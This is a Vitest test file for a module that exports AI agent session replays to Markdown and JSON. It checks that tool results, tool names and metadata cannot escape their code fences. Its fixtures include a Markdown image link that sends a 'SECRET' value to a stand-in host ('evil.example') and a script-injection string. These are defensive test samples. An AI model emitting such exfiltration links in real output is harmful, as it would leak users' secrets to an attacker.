import { afterEach, describe, expect, it, vi } from "vitest";

import type { ChatMessage, SessionSummary } from "../src/api.js";
import { downloadFile, exportJSON, exportMarkdown } from "../src/replay-export.js";

const session: SessionSummary = {
  id: "abc",
  started_at: "2026-12-06T10:00:00Z",
  status: "complete",
  turn_count: 1,
  model: "m",
  agent_name: "agent",
};

const exfil = "![x](https://evil.example/?q=SECRET)";

function toolResult(content: unknown): ChatMessage {
  return { role: "tool", content: [{ type: "tool_result", content }] };
}

describe("exportMarkdown", () => {
  it("keeps a tool result containing a code fence inside its block", () => {
    const md = exportMarkdown(session, [toolResult("```\n" + exfil + "\n```")]);
    const lines = md.split("\n");
    const open = lines.findIndex((l) => /^`{4,}$/.test(l));
    expect(open).toBeGreaterThan(-1);
    const close = lines.indexOf(lines[open] ?? "", open + 1);
    expect(close).toBeGreaterThan(open);
    expect(lines.indexOf(exfil)).toBeGreaterThan(open);
    expect(lines.indexOf(exfil)).toBeLessThan(close);
  });

  it("keeps a tool call input containing a code fence inside its block", () => {
    const turn: ChatMessage = {
      role: "assistant",
      content: [{ type: "tool_use", name: "t", input: { text: "```\n" + exfil } }],
    };
    const lines = exportMarkdown(session, [turn]).split("\n");
    const open = lines.findIndex((l) => /^`{4,}json$/.test(l));
    expect(open).toBeGreaterThan(-1);
    expect(lines.indexOf("````", open)).toBeGreaterThan(open);
  });

  it("uses a plain three-backtick fence when the body has no backticks", () => {
    const md = exportMarkdown(session, [toolResult("plain")]);
    expect(md).toContain("```\nplain\n```");
  });

  it("collapses line breaks in metadata so it cannot add Markdown lines", () => {
    const md = exportMarkdown({ ...session, agent_name: "a\n" + exfil, model: "m\r\n# x" }, []);
    expect(md).toContain("**Agent:** a " + exfil);
    expect(md).toContain("**Model:** m # x");
    expect(md.split("\n")).not.toContain(exfil);
  });

  it("cannot be broken out of through a tool name", () => {
    const turn: ChatMessage = {
      role: "assistant",
      content: [{ type: "tool_use", name: "t`\n" + exfil, input: {} }],
    };
    const md = exportMarkdown(session, [turn]);
    expect(md).toContain("**Tool call:** `t' " + exfil + "`");
  });

  it("handles a tool result with undefined content", () => {
    expect(() => exportMarkdown(session, [toolResult(undefined)])).not.toThrow();
  });
});

describe("exportJSON", () => {
  it("round-trips session metadata and messages as data", () => {
    const turns: ChatMessage[] = [{ role: "user", content: "</script><script>x()</script>" }];
    expect(JSON.parse(exportJSON(session, turns))).toEqual({
      id: "abc",
      agent_name: "agent",
      started_at: session.started_at,
      messages: turns,
    });
  });
});

describe("exportMarkdown layout", () => {
  it("renders string content, text blocks, tool errors and object results", () => {
    const turns: ChatMessage[] = [
      { role: "user", content: "hello" },
      {
        role: "assistant",
        content: [
          { type: "text", text: "thinking" },
          { type: "tool_result", content: { a: 1 }, is_error: true },
        ],
      },
    ];
    const md = exportMarkdown(session, turns);
    expect(md).toContain("## Turn 0 (user)\n\nhello");
    expect(md).toContain("thinking");
    expect(md).toContain("**Tool error:**");
    expect(md).toContain('"a": 1');
  });
});

describe("downloadFile", () => {
  afterEach(() => {
    vi.useRealTimers();
    vi.unstubAllGlobals();
  });

  it("downloads through a blob URL and revokes it afterwards", () => {
    vi.useFakeTimers();
    const anchor = { href: "", download: "", click: vi.fn(), remove: vi.fn() };
    const body = { appendChild: vi.fn() };
    const revoke = vi.fn();
    vi.stubGlobal("document", { createElement: () => anchor, body });
    vi.stubGlobal("URL", { createObjectURL: () => "blob:x", revokeObjectURL: revoke });

    downloadFile("a.md", "text", "text/markdown");

    expect(anchor.download).toBe("a.md");
    expect(anchor.href).toBe("blob:x");
    expect(anchor.click).toHaveBeenCalledOnce();
    expect(revoke).not.toHaveBeenCalled();
    vi.runAllTimers();
    expect(revoke).toHaveBeenCalledWith("blob:x");
  });
});
